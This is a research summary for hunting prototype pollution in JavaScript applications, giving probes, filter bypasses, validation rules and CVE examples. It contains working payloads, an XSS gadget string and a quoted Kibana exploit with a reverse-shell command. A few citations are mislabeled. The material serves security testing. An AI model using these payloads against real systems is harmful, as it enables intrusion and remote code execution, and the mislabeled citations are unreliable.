# Prototype Pollution — Hunting Research Summary

Research compiled to upgrade `prototype_pollution-hunting` (OWASP surface · CWE-1321 · OWASP A08:2021 · WSTG-INJT-22). Grounded in OWASP WSTG, OWASP cheat sheets, PortSwigger (Web Security Academy + research), MDN, CWE, and CVE/NVD data.

---

## Prerequisites

**Knowledge required**
- JavaScript prototype chain: `Object.prototype` is inherited by nearly every object; property lookup walks the chain; `__proto__` is an accessor that resolves to the prototype of a given object.
- Two distinct contexts:
  - **Client-side (CSPP):** exploitable in the victim's browser; typically chains to DOM XSS or security-control bypass.
  - **Server-side (SSPP):** pollutes the Node.js process state; chains to DoS, authz bypass, or RCE via process-level gadgets.

**Tooling**
- Burp Suite + browser (for crafting JSON/body payloads and observing headers/status).
- DOM Invader (built into Burp's embedded browser) for automatic source + gadget discovery.
- Console verification: `({}).polluted` / `Object.prototype.polluted` after a probe.
- Code search: recursive merge/clone/extend/deep-assign helpers, path-setter functions, `JSON.parse` + merge steps.

**Distinguish from lookalikes**
- NOT the same as HTTP Parameter Pollution (WSTG notes the names only, unrelated).
- NOT the same as XSS; PP is a data-injection primitive that needs a gadget.

**Grep patterns for source hunting**
- Recursive merge / clone / extend: `merge`, `deepMerge`, `cloneDeep`, `$.extend`, `_.merge`, `lodash.merge`, `deep-merge`, `extend`, `assignDeep`.
- Path-based setters: `set(obj, path, value)`, `unflatten`, `parsePath`.
- Parsers that materialize objects from input: `JSON.parse`, query-string parsers, cookie parsers, form parsers.

---

## Signals

**Entry points (sources)**
- URL query string and URL fragment (hash) using bracket or dotted notation: `?__proto__[key]=value` / `?__proto__.key=value`.
- JSON request bodies that are deserialized and then merged/cloned (config, profile, settings endpoints are prime candidates).
- Other structured inputs parsed into nested objects: form data, cookies, headers.
- Note: query strings may be parsed by different parsers (`qs`, `querystring`, `URLSearchParams`) with different `__proto__` handling — a sink reachable through one parser may be blocked in another.

**Behavioral indicators (server-side; nothing may be reflected)**
- Change in HTTP status, headers, or content negotiation after polluting a framework-internal property.
- JSON response that suddenly becomes pretty-printed when it previously was not (polluting `json spaces` on Express).
- A property the client never sent appearing in subsequent JSON responses.
- Error-based: overwriting `toString`/`valueOf` on the prototype can crash the process or return HTTP 500.

**Behavioral indicators (client-side)**
- Property set on the prototype is visible in the console on a brand-new, untouched object: `({}).polluted` returns `"yes"`.
- Attacker-controlled values reach a getter-based API: `localStorage.foo` returns a polluted value.

**Gadget symptoms to hunt for**
- Insecure defaults read from an object without local definition, e.g. `config.transport_url || defaults.transport_url`.
- Template engines / output functions read attacker-influenced keys.
- Child-process/spawn calls that consume polluted `env` or option objects.
- `setTimeout`/`eval` sinks fed by polluted configuration values.

---

## Techniques

**Standard probes (server-side)**
```json
{"__proto__":{"polluted":"yes"}}
{"constructor":{"prototype":{"polluted":"yes"}}}
{"__proto__":{"json spaces":10}}
```
- Confirm by a later JSON response being indented (Express `json spaces`) or any externally visible change.

**Standard probes (client-side, URL)**
```
https://target/#__proto__[testpolluted]=reflected
https://target/#constructor[prototype][testpolluted]=reflected
```
- Then in the browser console: `({}).testpolluted` → `"reflected"` confirms a source.

**Bypass techniques**
- **`constructor.prototype` path:** when a filter strips the literal key `__proto__`, `{"constructor":{"prototype":{"<key>":"<value>"}}}` still reaches `Object.prototype` because `obj.constructor.prototype === Object.prototype` for plain objects.
- **Non-recursive reconstruction:** `__pro__proto__to__` survives a single-pass string strip and resolves to `__proto__` after the filter runs once.
- **Alternate accessors:** `Object.getPrototypeOf(obj)` / `obj.constructor.prototype` instead of `__proto__`.
- **Case manipulation:** `__PROTO__`, `__Proto__` are ordinary string keys in JS (the magic setter is case-sensitive at engine level); they only beat case-insensitive filters.
- **Unicode/escape obfuscation of raw text:** `\u005F\u005Fproto\u005F\u005F` in JSON text bypasses a literal-string filter; only a *parsed* key check is fully effective.
- **URL/encoding variants:** percent-encoded keys (`%5F%5Fproto%5F%5F`), parameter-pollution duplicates, alternate Content-Types, and double-encoding — test one rung of the encoding ladder at a time.

**Server-side impact probes (non-destructive and reversible)**
- `__proto__.status = 555` → watch for status-code override.
- `__proto__.content-type` / charset override → watch response headers.
- `__proto__.json spaces` → watch for pretty-printed JSON (Express).
- `__proto__.toString` / `valueOf` → watch for 500s (error-based).

**Gadget identification**
- Find defaults read without explicit local definition; map polluted properties to a sink (`innerHTML`, `script.src`, `eval`, `child_process.spawn`).
- Probe with benign values first — a known-good read establishes the sink before testing.
- Map polluted properties to security-sensitive decisions: ACL flags, admin checks, template names, environment/option fields consumed by child processes.

**Exploitation (impacting, use caution in scope)**
- RCE via `child_process.spawn` consuming polluted env/options (e.g., `NODE_OPTIONS` to load a hostile module before the app starts).
- Authz bypass via polluted flags (`isAdmin`, `role`).
- Denial of service via corrupting built-in prototype methods (`toString`, `valueOf`, `toFixed`).

---

## Validation

**Bar for a reportable finding**
1. **Two requests, one changed variable.** Baseline vs attack with identical method/headers/cookies.
2. **Cross-request inheritance.** A property set via a payload in request N must be observable on an object/branch never sent the payload (request N+1). A change that disappears within the same request is not prototype pollution.
3. **Content, not status code.** Actual response content/status, headers, or behavior must change; proxies, WAFs, and error handlers produce status-only differentials.
4. **Reproduction.** Re-run the attack value ≥3 times to rule out timing, nonce, and ordering noise.
5. **Gadget confirmation.** Show the polluted property is consumed by code in a security-sensitive decision, not just present.
6. **Document as single-account evidence if applicable** — and note when impact is unconfirmed.

**Verification commands/observations**
- Client-side: `({}).polluted === true` in the same process, or reading an inherited property from a fresh object.
- Server-side: a later JSON response reflecting a property the client never sent; a framework-internal change (indentation, status, header).
- Prototype identity check: `Object.getPrototypeOf(result) === Object.prototype` plus `Object.getOwnPropertyNames(result)` containing no prototype keys.

**Negative controls**
- Send the payload to an endpoint that clearly does not merge; expect no effect.
- Send benign values; expect identical responses.
- If a plain attack value is rejected with 400/403, the control must be identical except for that one variable — otherwise no attribution.

---

## FP rules (what is NOT a finding)

1. **Shallow copy is not pollution.** Top-level `Object.assign(target, source)` and spread do not walk the prototype chain; they copy own enumerable properties. Caveat: a top-level `__proto__` key in `source` can still *redirect the target object's own prototype*, so flag it as a defect different from global pollution, not as PP.
2. **Top-level key allowlist is bypassed by nesting.** Rejecting `__proto__`/`constructor`/`prototype` at the top level of a body is defeated when the dangerous key sits one or more levels down (`{"profile":{"__proto__":{...}}}`).
3. **Status-code-only differences are not proof.** Intermediaries, proxies, and error handlers produce status deltas without any object being mutated.
4. **Case variants are not magic keys in JS.** `__PROTO__`,`__Proto__`,`__pRoTo__` are plain properties; they do not write to the prototype chain. They only demonstrate filter bypass, not exploitation.
5. **Single-pass string stripping is bypassed by reconstruction.** `__pro__proto__to__` reassembles to `__proto__` after one pass; recursive/filtered checks at every level are required.
6. **Freezing prototypes is defense-in-depth, not a detection false-positive.** `Object.freeze(Object.prototype)` breaks library compatibility; it does not make a vulnerable merge safe.
7. **A polluted value must be observable.** If the only evidence is the key existing on the *payload object itself* (e.g., `hasOwnProperty('__proto__')` true) with no later inheritance, it is not pollution.
8. **A sink must be reachable.** Grep for `merge`/`extend` alone is not a finding; confirm the user input actually reaches the sink with the special key unsupervised.
9. **A finding must be reproducible.** One-off anomalies (timing, ordering, nonce) are not PP.
10. **The tool's own output is the suspect, not the verdict.** Automated scanners report candidate patterns; every report needs the two-level differential + cross-request confirmation before it is recorded as a finding.

---

## Edge cases

- **`constructor.prototype` is the escape hatch.** When `__proto__` is stripped, `{"constructor":{"prototype":{...}}}` still reaches `Object.prototype` for ordinary objects (`({}).constructor.prototype === Object.prototype`).
- **Case sensitivity of the magic key.** The engine treats `__proto__` specially (case-sensitive); `__PROTO__` is a normal key. Filters can be case-insensitive while the engine is not — the two layers disagree.
- **Parser-specific behavior.** Node's `qs` vs `querystring`: `qs` with `allowPrototypes: true` passes `__proto__` through, while the legacy `querystring` module treats it as a normal key. Same endpoint, different parsers, different risk. `URLSearchParams` also handles `__proto__` differently (it keeps it as a normal key unless merged recursively).
- **Unicode/encoding ladders.** Percent-encoding, double-encoding, UTF-16, and escaped JSON text can defeat raw-text filters; apply one ladder rung at a time and verify the layer that actually parses the payload.
- **Headers as sources.** Custom headers or forwarded headers parsed into objects (e.g., `X-Forwarded-For` reassembled into a client object) can be pollution vectors; treat headers as untrusted input.
- **Non-`Object.prototype` targets.** Pollution of `Array.prototype`, `Number.prototype`, `String.prototype` affects coercion and iteration globally and can cause DoS (`{}.toString` replaced, `toFixed` smeared).
- **Error-/DoS-based detection.** Overwriting `toString`/`valueOf` is a reliable side channel on server-side targets where nothing else reflects.
- **Nil-prototype objects.** `Object.create(null)` targets have no prototype, so `__proto__` is a plain key and merge into them cannot touch the shared chain — but copying that data into a normal object later re-opens the vector.
- **`JSON.parse` alone is not pollution.** `JSON.parse` creates an own property; the pollution happens only at the subsequent recursive merge/assignment step.
- **Single-request isolation.** If the polluted object is not reachable from a later request or an unrelated object in the same process, the finding is not exploitable — record it as such.
- **Filters that strip the key but not the value.** An endpoint that rejects the whole request when `__proto__` appears (400) vs one that silently drops the key produce different signals; both are safe-*only-if*-the-drop is applied at every recursion level.
- **Deep clones with null prototypes.** `structuredClone` and null-prototype targets are immune to `__proto__` pollution but not to all gadget chains — verify the target object hierarchy.
- **Tool naming collision.** "HTTP Parameter Pollution" is a different vulnerability (WSTG) and must not be reported as prototype pollution.

---

## Examples

**CVE-2019-7609 — Kibana Timelion RCE (CVSS 10.0, in CISA KEV)**
- `POST /api/timelion/run` (or Timelion UI) with:
  ```
  .es(*).props(label.__proto__.env.AAAA='require("child_process").exec("bash -i >& /dev/tcp/127.0.0.1/6666 0>&1");//')
  .props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')
  ```
- Poisons `Object.prototype.env` and `NODE_OPTIONS`; on canvas render, Kibana spawns a Node subprocess with the polluted env → RCE as the Kibana process. Gadget: `child_process.spawn` reading polluted `env` options.

**Kibana HackerOne reports — lodash.template gadget RCE (7.6.2, 7.7.0)**
- `lodash.template` reads attacker-influenced options from polluted state; CVEs #852613 and #861744, both RCE.

**CVE-2025-13465 — Lodash `_.unset` / `_.omit` prototype pollution (2026-01-21)**
- Lodash 4.0.0–4.17.22 vulnerable to prototype pollution via crafted paths; specifically allows *deleting* properties from built-in prototypes (`Object.prototype`, `Number.prototype`, `String.prototype`).
- CVSS 3.1 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N); CVSS v4 6.9.
- **Incomplete fix — CVE-2026-2950:** the guard only handled string key members and literal `constructor.prototype` sequences; bypassed with array-wrapped path segments (`[['constructor'],['keys']]`), `constructor` static methods, and primitive roots. Patched in lodash 4.17.23+ / lodash-es/lodash-amd 4.18.0+.

**Client-side gadgets**
- `transport_url` default in config builders → DOM XSS: `?__proto__[transport_url]=data:,alert(1);//` (value ends up inside a `<script src>`).
- Google Analytics `hitCallback` → `setTimeout` → DOM XSS.
- Google Tag Manager `sequence` → `eval` sink (trailing `-` required to neutralise a numeric expression).
- `Object.defineProperty` gadget: polluting `value`/`configurable` in descriptors overwrites properties that the app made unconfigurable/unwritable.

**Library gadget map to include in skill materials**
- `lodash.merge` / `_.merge` → global merge gadget.
- `jQuery.extend` (legacy) → deep-extend gadget.
- `qs` (allowPrototypes) → parser gadget.
- `lodash.template` → template-output gadget (Kibana context).
- `child_process.spawn` env/options → RCE gadget (server-side).

---

## Sources

**Authoritative references**
- OWASP WSTG — Prototype Pollution (WSTG-INJT-22): https://wstg.owasp.org/latest/4-Web_Application_Security_Testing/07-Injection/22-Prototype_Pollution/
- OWASP Prototype Pollution Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html
- OWASP JavaScript and TypeScript Security Cheat Sheet (Object/Property Safety + PP): https://cheatsheetseries.owasp.org/cheatsheets/JavaScript_and_TypeScript_Security_Cheat_Sheet.html
- PortSwigger Web Security Academy — What is prototype pollution: https://portswigger.net/web-security/prototype-pollution (sources, sinks, gadgets)
- PortSwigger Research — Widespread prototype pollution gadgets (2022): https://portswigger.net/research/widespread-prototype-pollution-gadgets
- MDN — JavaScript prototype pollution: https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/Prototype_pollution
- OWASP CWE-1321: https://cwe.mitre.org/data/definitions/1321.html
- HoLyVieR — Prototype Pollution Attacks in NodeJS Applications (NorthSec 2018): https://github.com/HoLyVieR/prototype-pollution-nsec18
- OWASP-Hunting/Prototype-Pollution repo: https://github.com/owasp/owasp-hunting/tree/main/Prototype-Pollution

**Exploit/impact references**
- CVE-2019-7609 (Kibana Timelion RCE): https://nvd.nist.gov/vuln/detail/CVE-2019-7609
- CVE-2025-13465 (Lodash `_.unset`/`_.omit`): https://nvd.nist.gov/vuln/detail/CVE-2025-13465
- CVE-2026-2950 (Lodash incomplete fix): https://nvd.nist.gov/vuln/detail/CVE-2026-2950
- Kibana HackerOne #852613 / #861744 (RCE via lodash.template): OWASP-Hunting Prototype-Pollution repo
- PayloadAllTheThings — Prototype Pollution: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/main/Prototype%20Pollution/README.md
- BlackFan — Client-Side Prototype Pollution: https://github.com/BlackFan/client-side-prototype-pollution
- yuske/silent-spring & server-side-prototype-pollution gadget repos: https://github.com/yuske

**Detection / tooling references**
- Burp DOM Invader (built-in): https://portswigger.net/burp/documentation/desktop/tools/dom-invader
- ppmap (client-side PP scanner): https://github.com/kleiton0x00/ppmap
- ppfuzz: https://github.com/dwisiswant0/ppfuzz
- Server-Side Prototype Pollution Scanner (Burp extension, Gareth Heyes): https://github.com/GerbenZijnen/server-side-prototype-pollution
- PortSwigger lab write-ups (client-side and server-side PP labs): https://portswigger.net/web-security/prototype-pollution/labs

**Toolchain notes**
- Client-side scanners: ppmap, ClientSidePrototypePollution.
- Server-side scanners: PPScan (AhmedMohamedDev), Burp Prototype Pollution Scanner extension, Server-Side Prototype Pollution Scanner.
